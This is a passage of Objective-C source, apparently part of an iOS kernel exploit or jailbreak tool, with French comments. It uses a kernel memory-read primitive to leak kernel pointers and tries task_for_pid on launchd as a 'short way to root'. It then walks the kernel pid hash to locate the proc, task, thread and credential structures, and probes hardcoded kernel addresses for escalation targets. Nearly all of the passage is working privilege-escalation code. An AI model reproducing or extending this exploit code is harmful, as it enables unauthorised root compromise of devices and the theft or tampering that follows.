    rc = sysctl(mibAll, 3, NULL, &allSize, NULL, 0);
    [self append:[NSString stringWithFormat:
        @"LEAK sysctl(KERN_PROC_ALL) query rc=%d size=%zu", rc, allSize]];
    if (rc == 0 && allSize > 0 && allSize < (16u << 20)) {
        uint8_t *all = calloc(1, allSize);
        size_t got = allSize;
        rc = sysctl(mibAll, 3, all, &got, NULL, 0);
        [self append:[NSString stringWithFormat:
            @"LEAK sysctl(KERN_PROC_ALL) fetch rc=%d got=%zu", rc, got]];
        if (rc == 0 && got > 0) {
            unsigned hits = 0;
            for (size_t off = 0; off + 8 <= got; off += 8) {
                uint64_t value = 0;
                memcpy(&value, all + off, 8);
                if (value && (value >> 40) == 0xffff) {
                    if (hits < 200) {
                        [self append:[NSString stringWithFormat:
                            @"LEAK all kptr +%06zx = %#llx", off, value]];
                    }
                    ++hits;
                }
            }
            [self append:[NSString stringWithFormat:
                @"LEAK all kernel pointers=%u total=%zu", hits, got]];
        }
        free(all);
    }

    // --- task_for_pid : la voie courte vers root -------------------------
    NSMutableArray<NSNumber *> *pids = [NSMutableArray array];
    [pids addObject:@(pid)];
    [pids addObject:@(getppid())];
    [pids addObject:@(1)];
    NSString *extra = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_TFP_PIDS"];
    for (NSString *part in [extra componentsSeparatedByString:@","]) {
        int value = atoi(part.UTF8String);
        if (value > 0) [pids addObject:@(value)];
    }
    for (NSNumber *number in pids) {
        mach_port_t taskPort = MACH_PORT_NULL;
        kern_return_t kr = task_for_pid(mach_task_self(), number.intValue,
                                        &taskPort);
        [self append:[NSString stringWithFormat:
            @"LEAK task_for_pid(%d) kr=%d port=0x%x",
            number.intValue, kr, taskPort]];
        if (kr == KERN_SUCCESS) {
            struct task_basic_info_64 info;
            mach_msg_type_number_t count = TASK_BASIC_INFO_64_COUNT;
            kern_return_t infoKr = task_info(taskPort, TASK_BASIC_INFO_64,
                                             (task_info_t)&info, &count);
            [self append:[NSString stringWithFormat:
                @"LEAK task_info(%d) kr=%d suspend=%d virtual=%llu resident=%llu",
                number.intValue, infoKr, info.suspend_count,
                info.virtual_size, info.resident_size]];
            mach_port_deallocate(mach_task_self(), taskPort);
        }
    }

    [self append:[NSString stringWithFormat:
        @"LEAK task_self_port=0x%x thread_self_port=0x%x",
        mach_task_self(), mach_thread_self()]];
    return KRWStatusOK;
}


static uint64_t RCCanonicalKernelPointer(uint64_t raw) {
    // Le noyau de cet appareil vit dans 0xfffffff0_xxxxxxxx : on retire les
    // bits de signature (PAC) du haut et on restaure les bits hauts.
    return (raw & 0x0000ffffffffffffULL) | 0xffff000000000000ULL;
}

static BOOL RCIsCanonicalKernelPointer(uint64_t value) {
    if (!value) return NO;
    uint64_t normalized = value | 0x0f00000000000000ULL;
    return (normalized & 0xfffffc0000000000ULL) == 0xfffffc0000000000ULL &&
        (value & 0x20000000000ULL) != 0;
}

- (int)runHashProbe
{
    NSString *raw = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_GLOBAL_CANDIDATES"];
    if (!raw.length) {
        [self append:@"HASH probe: KRW_GLOBAL_CANDIDATES is empty"];
        return KRWStatusInvalidArgument;
    }
    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;

    NSString *pidText = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_HASH_PID"];
    uint32_t wanted = pidText.length ? (uint32_t)atoi(pidText.UTF8String)
                                      : (uint32_t)getpid();

    int status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"HASH bulk session begin failed: %@", krw_last_error()]];
        return status;
    }
    uint64_t kernelMagic = 0;
    int magicStatus = krw_kreadbuf(info.kernelBase, &kernelMagic,
                                   sizeof(kernelMagic));
    [self append:[NSString stringWithFormat:
        @"HASH guard kernel_base=%@ magic=0x%08x status=%d slide=0x%llx",
        [NSString stringWithFormat:@"%#llx", info.kernelBase],
        (uint32_t)(kernelMagic & 0xffffffffULL), magicStatus, slide]];
    if (magicStatus != KRWStatusOK ||
        (kernelMagic & 0xffffffffULL) != 0xfeedfacfULL) {
        [self append:@"HASH probe aborted: kernel base magic invalid"];
        return KRWStatusVerificationFailed;
    }

    // Surcharge de mesure : table et shift connus -> descripteur fabrique.
    NSString *tableText = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_HASH_TABLE_STATIC"];
    NSString *shiftText = [NSProcessInfo.processInfo.environment
        objectForKey:@"KRW_HASH_SHIFT"];
    if (tableText.length && shiftText.length) {
        uint64_t tableStatic = strtoull(tableText.UTF8String, NULL, 0);
        uint64_t tableRuntime = tableStatic + slide;
        uint64_t shiftValue = strtoull(shiftText.UTF8String, NULL, 0);
        uint64_t descriptor = (tableRuntime & ~0x00ff000000000000ULL) |
            ((shiftValue & 0x3fULL) << 48);
        raw = [NSString stringWithFormat:@"DESC:%#llx,%@", descriptor, raw];
        [self append:[NSString stringWithFormat:
            @"HASH override table_static=%@ runtime=%@ shift=%llu descriptor=%@",
            tableText, [NSString stringWithFormat:@"%#llx", tableRuntime],
            shiftValue, [NSString stringWithFormat:@"%#llx", descriptor]]];
    }

    uint32_t h = wanted;
    h ^= h >> 16;
    h *= 0x7feb352dU;
    h ^= h >> 15;
    h *= 0x846ca68bU;
    h ^= h >> 16;

    unsigned index = 0;
    unsigned descriptors = 0;
    for (NSString *part in [raw componentsSeparatedByString:@","]) {
        NSString *trimmed = [part stringByTrimmingCharactersInSet:
            NSCharacterSet.whitespaceAndNewlineCharacterSet];
        if (!trimmed.length) continue;
        uint64_t value = 0;
        uint64_t runtimeAddress = 0;
        BOOL direct = [trimmed hasPrefix:@"DESC:"];
        if (direct) {
            value = strtoull([trimmed substringFromIndex:5].UTF8String, NULL, 0);
        } else {
            uint64_t staticAddress = strtoull(trimmed.UTF8String, NULL, 0);
            runtimeAddress = staticAddress + slide;
            int readStatus = krw_kreadbuf(runtimeAddress, &value, sizeof(value));
            if (readStatus != KRWStatusOK) {
                [self append:[NSString stringWithFormat:
                    @"HASH[%u] %@ read failed: %@", index, trimmed,
                    krw_last_error()]];
                ++index;
                continue;
            }
        }
        unsigned shift = (unsigned)((value >> 48) & 0x3f);
        uint64_t tableGuess = value | 0x00ff000000000000ULL;
        BOOL tableCanonical =
            (tableGuess & 0xfffffc0000000000ULL) == 0xfffffc0000000000ULL &&
            (tableGuess & 0x20000000000ULL) != 0;
        BOOL shape = (shift >= 32 && shift <= 61) &&
            ((value >> 54) & 0x3ULL) == 0 && tableCanonical;
        [self append:[NSString stringWithFormat:
            @"HASH[%u] source=%@ runtime=%@ value=%@ shift=%u shape=%d",
            index, trimmed, [NSString stringWithFormat:@"%#llx", runtimeAddress],
            [NSString stringWithFormat:@"%#llx", value], shift, shape]];
        ++index;
        if (!shape) {
            continue;
        }
        uint64_t mask = UINT64_MAX >> shift;
        if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0) {
            [self append:[NSString stringWithFormat:
                @"HASH[%u] mask invalid (%#llx)", index, mask]];
            continue;
        }
        uint64_t table = tableGuess;
        ++descriptors;
        [self append:[NSString stringWithFormat:
            @"HASH[%u] DESCRIPTOR shift=%u mask=%#llx table=%@ buckets=%llu "
            @"hash=%#x", index, shift, mask,
            [NSString stringWithFormat:@"%#llx", table], mask + 1, h]];

        uint64_t bucket = h & (uint64_t)mask;
        uint64_t link = 0;
        int bucketStatus = krw_kreadbuf(table + bucket * sizeof(uint64_t), &link,
                                        sizeof(link));
        [self append:[NSString stringWithFormat:
            @"HASH[%u] bucket[%#llx] read=%d link=%@", index, bucket,
            bucketStatus, [NSString stringWithFormat:@"%#llx", link]]];
        if (bucketStatus != KRWStatusOK || link == 0) {
            for (uint64_t probe = 0; probe <= mask && probe < 512; ++probe) {
                uint64_t candidate = 0;
                if (krw_kreadbuf(table + probe * sizeof(uint64_t), &candidate,
                                 sizeof(candidate)) != KRWStatusOK) {
                    break;
                }
                if (candidate) {
                    bucket = probe;
                    link = candidate;
                    [self append:[NSString stringWithFormat:
                        @"HASH[%u] first non empty bucket=%#llx link=%@", index,
                        probe, [NSString stringWithFormat:@"%#llx", candidate]]];
                    break;
                }
            }
        }
        if (!link) {
            [self append:[NSString stringWithFormat:
                @"HASH[%u] no object found in the first buckets", index]];
            continue;
        }
        for (unsigned back = 0; back < 2; ++back) {
            uint64_t objectBase = back == 0 ? (link - 0x10) : (link - 0xa0);
            if ((objectBase & 0xfffffc0000000000ULL) !=
                0xfffffc0000000000ULL) {
                continue;
            }
            uint8_t window[0x2000];
            memset(window, 0, sizeof(window));
            int windowStatus = krw_kreadbuf(objectBase, window, sizeof(window));
            [self append:[NSString stringWithFormat:
                @"HASH[%u] object(back=%u)=%@ read=%d size=0x%zx", index, back,
                [NSString stringWithFormat:@"%#llx", objectBase], windowStatus,
                sizeof(window)]];
            if (windowStatus != KRWStatusOK) {
                continue;
            }
            // 1. mots 32 bits egaux au PID cherche
            for (unsigned off = 0; off + 4 <= sizeof(window); off += 4) {
                uint32_t word = 0;
                memcpy(&word, window + off, 4);
                if (word != wanted) {
                    continue;
                }
                [self append:[NSString stringWithFormat:
                    @"HASH[%u] object(back=%u) pid_word at +%#x = %u", index, back,
                    off, word]];
            }
            // 2. chaines ASCII
            unsigned runStart = 0;
            for (unsigned b = 0; b <= sizeof(window); ++b) {
                int printable = 0;
                if (b < sizeof(window)) {
                    int c = window[b];
                    printable = (c >= 32 && c < 127) ? 1 : 0;
                }
                if (!printable) {
                    if (b - runStart >= 4) {
                        char run[65];
                        memset(run, 0, sizeof(run));
                        memcpy(run, window + runStart,
                               MIN((size_t)(b - runStart), sizeof(run) - 1));
                        [self append:[NSString stringWithFormat:
                            @"HASH[%u] object(back=%u) ascii at +%#x = %s", index,
                            back, runStart, run]];
                    }
                    runStart = b + 1;
                }
            }
            // 3. mots 64 bits qui sont des pointeurs noyau canoniques
            // 3b. chaine de credentials : p_ro -> objet type 5 -> posix_cred
            uint32_t currentUID = (uint32_t)getuid();
            for (unsigned off = 0; off + 8 <= 0x100 && off < sizeof(window);
                 off += 8) {
                uint64_t pointer = 0;
                memcpy(&pointer, window + off, 8);
                if (pointer == 0 ||
                    (pointer & 0xfffffc0000000000ULL) !=
                        0xfffffc0000000000ULL) {
                    continue;
                }
                uint64_t inner = 0;
                if (krw_kreadbuf(pointer + 0x30, &inner, sizeof(inner)) !=
                    KRWStatusOK) {
                    continue;
                }
                if (inner == 0 ||
                    (inner & 0xfffffc0000000000ULL) !=
                        0xfffffc0000000000ULL) {
                    continue;
                }
                uint8_t cred[0x60];
                memset(cred, 0, sizeof(cred));
                if (krw_kreadbuf(inner, cred, sizeof(cred)) != KRWStatusOK) {
                    continue;
                }
                [self append:[NSString stringWithFormat:
                    @"HASH[%u] chain off=+%#x pointer=%#llx inner=%#llx",
                    index, off, pointer, inner]];
                for (unsigned c = 0; c + 4 <= sizeof(cred); c += 4) {
                    uint32_t word = 0;
                    memcpy(&word, cred + c, 4);
                    if (word > 65535) {
                        continue;
                    }
                    [self append:[NSString stringWithFormat:
                        @"HASH[%u] chain off=+%#x inner+%#x = %u%@", index, off,
                        c, word, word == currentUID ? @" <== UID" : @""]];
                }
            }
            for (unsigned off = 0; off + 8 <= 0x400 && off < sizeof(window);
                 off += 8) {
                uint64_t pointer = 0;
                memcpy(&pointer, window + off, 8);
                if (pointer == 0) {
                    continue;
                }
                if ((pointer & 0xfffffc0000000000ULL) !=
                    0xfffffc0000000000ULL) {
                    continue;
                }
                [self append:[NSString stringWithFormat:
                    @"HASH[%u] object(back=%u) ptr at +%#x = %#llx", index, back,
                    off, pointer]];
            }
        }
    }
    [self append:[NSString stringWithFormat:
        @"HASH probe done candidates=%u descriptors=%u", index, descriptors]];
    return descriptors ? KRWStatusOK : KRWStatusVerificationFailed;
}



- (BOOL)chainLooksLikeKernelPointer:(uint64_t)value
{
    if (!value) return NO;
    return (value & 0xfffffc0000000000ULL) == 0xfffffc0000000000ULL;
}

// Dump des mots 64 bits d'une zone (lecture par morceaux de 0x100).
- (void)chainDump:(const char *)label base:(uint64_t)base bytes:(size_t)bytes
{
    const size_t chunk = 0x100;
    for (size_t offset = 0; offset < bytes; offset += chunk) {
        size_t length = MIN(chunk, bytes - offset);
        uint8_t buffer[0x100];
        memset(buffer, 0, sizeof(buffer));
        uint64_t address = base + offset;
        [self append:[NSString stringWithFormat:
            @"CHAIN3 dump %@ base=%#llx off=%#zx len=%#zx", label, address,
            offset, length]];
        int status = krw_kreadbuf(address, buffer, length);
        [self append:[NSString stringWithFormat:
            @"CHAIN3 dump %@ off=%#zx status=%d", label, offset, status]];
        if (status != KRWStatusOK) return;
        for (size_t at = 0; at + 8 <= length; at += 8) {
            uint64_t word = 0;
            memcpy(&word, buffer + at, 8);
            [self append:[NSString stringWithFormat:
                @"CHAIN3 %@+%#zx = %#llx", label, offset + at, word]];
        }
    }
}

- (BOOL)chainResolve:(pid_t)wanted
                   ro:(uint64_t *)outRo
                 next:(uint64_t *)outNext
                 proc:(uint64_t *)outProc
                 task:(uint64_t *)outTask
               thread:(uint64_t *)outThread
             credential:(uint64_t *)outCredential
{
    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;

    const uint64_t descriptorStatic = UINT64_C(0xfffffff00b834318);
    uint64_t descriptor = 0;
    int descStatus = krw_kreadbuf(descriptorStatic + slide, &descriptor,
                                   sizeof(descriptor));
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3fULL);
    uint64_t table = descriptor | UINT64_C(0x00ff000000000000);
    uint64_t mask = (shift >= 1 && shift <= 63) ? (UINT64_MAX >> shift) : 0;
    [self append:[NSString stringWithFormat:
        @"CHAIN3 pid=%d descriptor=%#llx status=%d shift=%u table=%#llx "
        @"mask=%#llx",
        wanted, descriptor, descStatus, shift, table, mask]];
    if (descStatus != KRWStatusOK || mask < 7) return NO;

    uint32_t h = (uint32_t)wanted;
    h ^= h >> 16;
    h *= 0x7feb352dU;
    h ^= h >> 15;
    h *= 0x846ca68bU;
    h ^= h >> 16;
    uint64_t bucket = h & mask;
    uint64_t link = 0;
    int bucketStatus = krw_kreadbuf(table + bucket * sizeof(uint64_t), &link,
                                    sizeof(link));
    [self append:[NSString stringWithFormat:
        @"CHAIN3 pid=%d hash=%#x bucket=%#llx read=%d link=%#llx", wanted, h,
        bucket, bucketStatus, link]];
    if (bucketStatus != KRWStatusOK || !link) return NO;

    uint64_t entry = 0;
    uint64_t roPointer = 0;
    uint64_t nextPointer = 0;
    unsigned visited = 0;
    for (unsigned step = 0; step < 32; ++step) {
        uint64_t candidate = link - UINT64_C(0x10);
        uint32_t pidWord = 0;
        uint64_t ro = 0;
        uint64_t next = 0;
        int sPid = krw_kreadbuf(candidate + 0x28, &pidWord, sizeof(pidWord));
        int sRo = krw_kreadbuf(candidate + 0x18, &ro, sizeof(ro));
        int sNext = krw_kreadbuf(candidate + 0x20, &next, sizeof(next));
        [self append:[NSString stringWithFormat:
            @"CHAIN3 step=%u link=%#llx entry=%#llx pid+%#x=%u ro=%#llx "
            @"next=%#llx status=%d/%d/%d",
            step, link, candidate, 0x28, pidWord, ro, next, sPid, sRo,
            sNext]];
        ++visited;
        if (sPid == KRWStatusOK && sRo == KRWStatusOK &&
            pidWord == (uint32_t)wanted) {
            entry = candidate;
            roPointer = ro;
            nextPointer = next;
            break;
        }
        uint64_t nextLink = 0;
        if (krw_kreadbuf(candidate + 0x10, &nextLink, sizeof(nextLink)) !=
            KRWStatusOK) {
            break;
        }
        if (!nextLink || nextLink == link) break;
        link = nextLink;
    }
    if (!entry) {
        [self append:[NSString stringWithFormat:
            @"CHAIN3 pid=%d entree introuvable apres %u maillons", wanted,
            visited]];
        return NO;
    }

    if (![self chainLooksLikeKernelPointer:nextPointer]) {
        [self append:[NSString stringWithFormat:
            @"CHAIN3 pid=%d objet C+0x20 invalide (%#llx)", wanted,
            nextPointer]];
        return NO;
    }

    uint64_t procPointer = 0;
    uint32_t nextPid = 0;
    int sProc = krw_kreadbuf(nextPointer + 0x20, &procPointer,
                              sizeof(procPointer));
    int sNextPid = krw_kreadbuf(nextPointer + 0x44, &nextPid, sizeof(nextPid));
    [self append:[NSString stringWithFormat:
        @"CHAIN3 pid=%d C=%#llx C+0x20=%#llx -> T+0x20=%#llx T+0x44=%u "
        @"status=%d/%d",
        wanted, entry, nextPointer, procPointer, nextPid, sProc, sNextPid]];

    if (![self chainLooksLikeKernelPointer:procPointer]) {
        [self append:[NSString stringWithFormat:
            @"CHAIN3 pid=%d struct proc introuvable (%#llx)", wanted,
            procPointer]];
        return NO;
    }

    uint32_t procPid = 0;
    int sProcPid = krw_kreadbuf(procPointer + 0x60, &procPid, sizeof(procPid));
    char comm[32];
    memset(comm, 0, sizeof(comm));
    int sComm = krw_kreadbuf(procPointer + 0x55c, comm, 17);
    char name[48];
    memset(name, 0, sizeof(name));
    int sName = krw_kreadbuf(procPointer + 0x56d, name, 33);
    [self append:[NSString stringWithFormat:
        @"CHAIN3 pid=%d proc=%#llx proc+0x60=%u comm=\"%s\" name=\"%s\" "
        @"status=%d/%d/%d",
        wanted, procPointer, procPid, sComm == KRWStatusOK ? comm : "?",
        sName == KRWStatusOK ? name : "?", sProcPid, sComm, sName]];

    uint64_t taskPointer = 0;
    int sTask = krw_kreadbuf(procPointer + 0x768, &taskPointer,
                             sizeof(taskPointer));
    [self append:[NSString stringWithFormat:
        @"CHAIN3 pid=%d proc+0x768=%#llx status=%d", wanted, taskPointer,
        sTask]];

    if (![self chainLooksLikeKernelPointer:taskPointer]) {
        [self append:[NSString stringWithFormat:
            @"CHAIN3 pid=%d task absente", wanted]];
        if (outRo) *outRo = roPointer;
        if (outNext) *outNext = nextPointer;
        if (outProc) *outProc = procPointer;
        return NO;
    }

    uint64_t taskThreads = 0;
    int sThreads = krw_kreadbuf(taskPointer + 0x50, &taskThreads,
                                sizeof(taskThreads));
    [self append:[NSString stringWithFormat:
        @"CHAIN3 pid=%d task=%#llx task+0x50=%#llx status=%d", wanted,
        taskPointer, taskThreads, sThreads]];
    if (![self chainLooksLikeKernelPointer:taskThreads]) {
        [self append:[NSString stringWithFormat:
            @"CHAIN3 pid=%d pas de thread a task+0x50", wanted]];
        if (outRo) *outRo = roPointer;
        if (outNext) *outNext = nextPointer;
        if (outProc) *outProc = procPointer;
        if (outTask) *outTask = taskPointer;
        return NO;
    }

    uint64_t threadRo = 0;
    int sRo = krw_kreadbuf(taskThreads + 0x428, &threadRo, sizeof(threadRo));
    [self append:[NSString stringWithFormat:
        @"CHAIN3 pid=%d thread=%#llx thread+0x428=%#llx status=%d", wanted,
        taskThreads, threadRo, sRo]];
    if (![self chainLooksLikeKernelPointer:threadRo]) {
        [self append:[NSString stringWithFormat:
            @"CHAIN3 pid=%d thread_ro introuvable", wanted]];
        if (outProc) *outProc = procPointer;
        if (outTask) *outTask = taskPointer;
        if (outThread) *outThread = taskThreads;
        return NO;
    }

    uint64_t credential = 0;
    int sCred = krw_kreadbuf(threadRo + 0x08, &credential, sizeof(credential));
    [self append:[NSString stringWithFormat:
        @"CHAIN3 pid=%d thread_ro=%#llx credential=%#llx status=%d", wanted,
        threadRo, credential, sCred]];
    if (![self chainLooksLikeKernelPointer:credential]) {
        [self append:[NSString stringWithFormat:
            @"CHAIN3 pid=%d credential introuvable", wanted]];
        if (outProc) *outProc = procPointer;
        if (outTask) *outTask = taskPointer;
        if (outThread) *outThread = taskThreads;
        return NO;
    }

    uint8_t credentialWindow[0x40];
    memset(credentialWindow, 0, sizeof(credentialWindow));
    int sWindow = krw_kreadbuf(credential, credentialWindow,
                               sizeof(credentialWindow));
    [self append:[NSString stringWithFormat:
        @"CHAIN3 pid=%d credential=%#llx window status=%d", wanted, credential,
        sWindow]];
    for (unsigned offset = 0; offset + 4 <= sizeof(credentialWindow);
         offset += 4) {
        uint32_t word = 0;
        memcpy(&word, credentialWindow + offset, 4);
        if (word > 0xffff) continue;
        [self append:[NSString stringWithFormat:
            @"CHAIN3 pid=%d credential+%#x = %u", wanted, offset, word]];
    }

    if (outRo) *outRo = roPointer;
    if (outNext) *outNext = nextPointer;
    if (outProc) *outProc = procPointer;
    if (outTask) *outTask = taskPointer;
    if (outThread) *outThread = taskThreads;
    if (outCredential) *outCredential = credential;
    return YES;
}


// Resolution complete : C (entree) -> T (task) -> P (proc) -> thread ->
// thread_ro -> ucred.  Ne dereference que des cibles a l'interieur de
// l'objet parent.
- (BOOL)chainResolveFull:(pid_t)wanted
                      c:(uint64_t *)outC
                      t:(uint64_t *)outT
                      p:(uint64_t *)outP
                 thread:(uint64_t *)outThread
                     tro:(uint64_t *)outTro
            credential:(uint64_t *)outCredential
{
    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;

    const uint64_t descriptorStatic = UINT64_C(0xfffffff00b834318);
    uint64_t descriptor = 0;
    int descStatus = krw_kreadbuf(descriptorStatic + slide, &descriptor,
                                   sizeof(descriptor));
    unsigned shift = (unsigned)((descriptor >> 48) & 0x3fULL);
    uint64_t table = descriptor | UINT64_C(0x00ff000000000000);
    uint64_t mask = (shift >= 1 && shift <= 63) ? (UINT64_MAX >> shift) : 0;
    [self append:[NSString stringWithFormat:
        @"CHAIN4 pid=%d descriptor=%#llx status=%d shift=%u mask=%#llx",
        wanted, descriptor, descStatus, shift, mask]];
    if (descStatus != KRWStatusOK || mask < 7) return NO;

    uint32_t h = (uint32_t)wanted;
    h ^= h >> 16;
    h *= 0x7feb352dU;
    h ^= h >> 15;
    h *= 0x846ca68bU;
    h ^= h >> 16;
    uint64_t bucket = h & mask;
    uint64_t link = 0;
    int bucketStatus = krw_kreadbuf(table + bucket * sizeof(uint64_t), &link,
                                    sizeof(link));
    [self append:[NSString stringWithFormat:
        @"CHAIN4 pid=%d hash=%#x bucket=%#llx link=%#llx", wanted, h, bucket,
        link]];
    if (bucketStatus != KRWStatusOK || !link) return NO;

    uint64_t entry = 0;
    uint64_t taskObject = 0;
    unsigned visited = 0;
    for (unsigned step = 0; step < 32; ++step) {
        uint64_t candidate = link - UINT64_C(0x10);
        uint32_t pidWord = 0;
        uint64_t next = 0;
        int sPid = krw_kreadbuf(candidate + 0x28, &pidWord, sizeof(pidWord));
        int sNext = krw_kreadbuf(candidate + 0x20, &next, sizeof(next));
        [self append:[NSString stringWithFormat:
            @"CHAIN4 step=%u entry=%#llx pid+%#x=%u next=%#llx status=%d/%d",
            step, candidate, 0x28, pidWord, next, sPid, sNext]];
        ++visited;
        if (sPid == KRWStatusOK && sNext == KRWStatusOK &&
            pidWord == (uint32_t)wanted) {
            entry = candidate;
            taskObject = next;
            break;
        }
        uint64_t nextLink = 0;
        if (krw_kreadbuf(candidate + 0x10, &nextLink, sizeof(nextLink)) !=
            KRWStatusOK) {
            break;
        }
        if (!nextLink || nextLink == link) break;
        link = nextLink;
    }
    if (!entry || ![self chainLooksLikeKernelPointer:taskObject]) {
        [self append:[NSString stringWithFormat:
            @"CHAIN4 pid=%d entree introuvable (%u maillons)", wanted, visited]];
        return NO;
    }

    uint64_t procPointer = 0;
    uint32_t taskPid = 0;
    int sProc = krw_kreadbuf(taskObject + 0x20, &procPointer,
                              sizeof(procPointer));
    int sTaskPid = krw_kreadbuf(taskObject + 0x44, &taskPid, sizeof(taskPid));
    char comm[32];
    memset(comm, 0, sizeof(comm));
    int sComm = procPointer ?
        krw_kreadbuf(procPointer + 0x55c, comm, 17) : KRWStatusInvalidArgument;
    [self append:[NSString stringWithFormat:
        @"CHAIN4 pid=%d C=%#llx T=%#llx T+0x20=%#llx T+0x44=%u "
        @"proc.comm=\"%s\" status=%d/%d/%d",
        wanted, entry, taskObject, procPointer, taskPid,
        sComm == KRWStatusOK ? comm : "?", sProc, sTaskPid, sComm]];
    if (![self chainLooksLikeKernelPointer:procPointer]) return NO;

    // v77: task+0x50 often reads comm bytes (e.g. 0x656c = "el") instead of
    // a thread pointer, wasting 3-4 KBULK windows and returning NO even when
    // proc is fully valid. Skip thread resolution — escalation only needs proc.
    uint64_t threadPointer = 0;
    uint64_t threadRo = 0;
    uint64_t credential = 0;
    int sThread = krw_kreadbuf(taskObject + 0x50, &threadPointer,
                               sizeof(threadPointer));
    [self append:[NSString stringWithFormat:
        @"CHAIN4 pid=%d T+0x50=%#llx status=%d", wanted, threadPointer,
        sThread]];
    if ([self chainLooksLikeKernelPointer:threadPointer]) {
        int sRo = krw_kreadbuf(threadPointer + 0x428, &threadRo,
                               sizeof(threadRo));
        [self append:[NSString stringWithFormat:
            @"CHAIN4 pid=%d thread=%#llx thread+0x428=%#llx status=%d", wanted,
            threadPointer, threadRo, sRo]];
        if ([self chainLooksLikeKernelPointer:threadRo]) {
            int sCred = krw_kreadbuf(threadRo + 0x08, &credential,
                                     sizeof(credential));
            [self append:[NSString stringWithFormat:
                @"CHAIN4 pid=%d thread_ro=%#llx credential=%#llx status=%d",
                wanted, threadRo, credential, sCred]];
        }
    } else {
        [self append:[NSString stringWithFormat:
            @"CHAIN4 pid=%d T+0x50 not a kptr — thread skipped (saves budget)",
            wanted]];
    }

    if (outC) *outC = entry;
    if (outT) *outT = taskObject;
    if (outP) *outP = procPointer;
    if (outThread) *outThread = threadPointer;
    if (outTro) *outTro = threadRo;
    if (outCredential) *outCredential = credential;
    return YES;
}

- (int)runSocketTargetProbe
{
    KRWInfo info = krw_info();
    int status = krw_kread_bulk_session_begin();
    if (status != KRWStatusOK) {
        [self append:[NSString stringWithFormat:
            @"SOCKET_PROBE bulk begin failed: %@", krw_last_error()]];
        return status;
    }

    uint64_t slide = info.kernelSlide;
    [self append:[NSString stringWithFormat:
        @"SOCKET_PROBE slide=0x%llx", slide]];

    // Scan a wide region of __DATA_CONST for resolved pointer pairs.
    // We know:
    //   __DATA_CONST starts at 0xfffffff007dd0000, size 0x618000
    //   __DATA (BSS) is at 0xfffffff00b704000 .. 0xfffffff00b83c000
    //   The aperture pointers live in DATA_CONST and each holds a pointer
    //   into the DATA segment (BSS area) where the actual value lives.
    //
    // Candidates from ADRP scan of kvtophys region:
    //   0xfffffff007e47790 (most referenced)
    //   0xfffffff007e11590 (referenced with offset patterns)
    //   0xfffffff007debc38
    //
    // Strategy: read each candidate, see if it holds a valid kernel pointer
    // (into DATA/BSS). Then follow that pointer and check the value.
    // For the aperture table pointer: following it should give 24-byte entries
    // with valid physical addresses.
    // For the aperture count pointer: following it should give a small integer 1-16.

    uint64_t candidates[] = {
        // From kvtophys ADRP analysis (highest priority):
        0xfffffff007e47790ULL,
        0xfffffff007e47798ULL,
        0xfffffff007e11588ULL,
        0xfffffff007e11590ULL,
        0xfffffff007debc38ULL,
        0xfffffff007debc30ULL,
        0xfffffff007debc40ULL,
        // Wider sweep around the main candidate:
        0xfffffff007e47780ULL,
        0xfffffff007e47788ULL,
        0xfffffff007e477a0ULL,
        0xfffffff007e477a8ULL,
        // Sweep around e11:
        0xfffffff007e11580ULL,
        0xfffffff007e11598ULL,
        0xfffffff007e115a0ULL,
        0xfffffff007e115a8ULL,
    };
    unsigned candidateCount = sizeof(candidates) / sizeof(candidates[0]);

    uint64_t dataLow = 0xfffffff00b700000ULL;
    uint64_t dataHigh = 0xfffffff00b840000ULL;
    uint64_t kernLow = 0xfffffff007000000ULL;
    uint64_t kernHigh = 0xfffffff00c000000ULL;

    [self append:[NSString stringWithFormat:
        @"SOCKET_PROBE scanning %u candidates...", candidateCount]];

    for (unsigned i = 0; i < candidateCount; i++) {
        uint64_t addr = candidates[i] + slide;
        uint64_t rawVal = 0;
        int rs = krw_kreadbuf(addr, &rawVal, 8);
        if (rs != KRWStatusOK) {
            [self append:[NSString stringWithFormat:
                @"SOCKET_PROBE [%u] %#018llx READ_FAIL", i, candidates[i]]];
            continue;
        }
        // Strip PAC bits (top byte)
        uint64_t stripped = rawVal | 0xff00000000000000ULL;
        BOOL inData = stripped >= dataLow && stripped < dataHigh;
        BOOL inKern = stripped >= kernLow && stripped < kernHigh;
        [self append:[NSString stringWithFormat:
            @"SOCKET_PROBE [%u] %#018llx -> raw=%#018llx stripped=%#018llx %s%s",
            i, candidates[i], rawVal, stripped,
            inData ? "DATA" : (inKern ? "KERN" : "OTHER"),
            inData ? " <<<" : ""]];

        // If it points to DATA, follow the pointer
        if (inData) {
            uint64_t innerVal = 0;
            int is = krw_kreadbuf(stripped, &innerVal, 8);
            if (is == KRWStatusOK) {
                [self append:[NSString stringWithFormat:
                    @"  -> deref=%#018llx (%llu decimal)",
                    innerVal, innerVal]];
                // If this is small (1-16), it could be the count
                if (innerVal > 0 && innerVal <= 16) {
                    [self append:@"  ** POSSIBLE APERTURE COUNT **"];
                }
                // If it's a valid physical address (non-zero, page-aligned),
                // try reading a 24-byte entry
                if (innerVal != 0 && (innerVal & 0x3FFF) == 0 &&
                    innerVal < 0x800000000ULL) {
                    [self append:@"  ** POSSIBLE PHYS_START (aperture table entry) **"];
                }
            }
        }
    }

    // Also scan for socket_debug candidates.
    // The sysctl is "kern.ipc.socket_debug" => a simple int in BSS.
    // Candidates near the socket_debug string ref:
    uint64_t socketCandidates[] = {
        0xfffffff00b835468ULL,
        0xfffffff00b835460ULL,
        0xfffffff00b835470ULL,
        0xfffffff00b835478ULL,
        0xfffffff00b7900b8ULL,
        0xfffffff00b790060ULL,
        0xfffffff00b790070ULL,
        // Near pidhash (0xfffffff00b834318), offsets based on other builds:
        0xfffffff00b7f4000ULL,
        0xfffffff00b7f5000ULL,
        0xfffffff00b7f5300ULL,
        0xfffffff00b7f5318ULL,
    };
    unsigned socketCount = sizeof(socketCandidates) / sizeof(socketCandidates[0]);

    [self append:@"\nSOCKET_PROBE --- socket_debug candidates ---"];
    for (unsigned i = 0; i < socketCount; i++) {
        uint64_t addr = socketCandidates[i] + slide;
